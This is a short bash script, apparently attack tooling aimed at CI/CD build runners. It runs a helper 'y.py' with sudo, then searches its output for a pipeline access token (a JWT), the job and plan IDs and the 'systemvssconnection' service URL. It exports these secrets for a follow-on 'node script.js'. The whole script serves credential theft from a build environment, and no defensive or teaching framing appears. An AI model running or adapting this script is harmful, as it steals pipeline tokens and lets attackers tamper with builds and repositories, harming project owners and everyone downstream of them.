#!/bin/bash
sudo python3 y.py > output
export ACCESS_TOKEN=$(strings output | grep -i accesstoken | grep '{"Data":{"token":"' | head -n1 | grep -Eo 'eyJ.*"' | cut -d'"' -f1)
export JOB_ID=$(strings output | grep -Eo '"jobid":".{36}"' | cut -d '"' -f4)
export PLAN_ID=$(strings output | grep -Eo '"planid":".{36}"' | cut -d '"' -f4)
export RUN_SERVICE_URL=$(strings output | grep -Eo '"name":"systemvssconnection","url":"https://.*/"' | cut -d '"' -f8)
node script.js
